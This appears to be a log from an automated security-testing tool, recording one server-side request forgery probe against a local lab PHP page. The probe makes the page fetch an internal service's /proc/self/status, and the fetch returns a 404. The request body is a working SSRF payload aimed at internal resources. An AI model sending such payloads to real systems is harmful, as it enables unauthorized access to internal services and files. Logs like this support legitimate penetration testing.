# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-6
- **Identifier**: ssrf_proc_self_status_test
- **Call ID**: 3EP88KhrI5gAxzy3MMIuEaXduYs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/proc/self/status
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (306 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 56
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fproc%2Fself%2Fstatus
[info] remote 127.0.0.1:8081 is open
[info] dns: 157ns, connect: 231.618µs, server: 38.094626ms, total: 39.134752ms
[info] response: HTTP/1.1 200 OK (body size: 802)
[info] request packet [size:306] saved to /home/djx/yakit-projects/temp/http-request-390423853.txt
[info] response packet [size:1000] saved to /home/djx/yakit-projects/temp/http-response-3208735988.txt
[info] response packet (1000 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 15:31:24 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 802

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/proc/self/status): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/proc/self/status" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
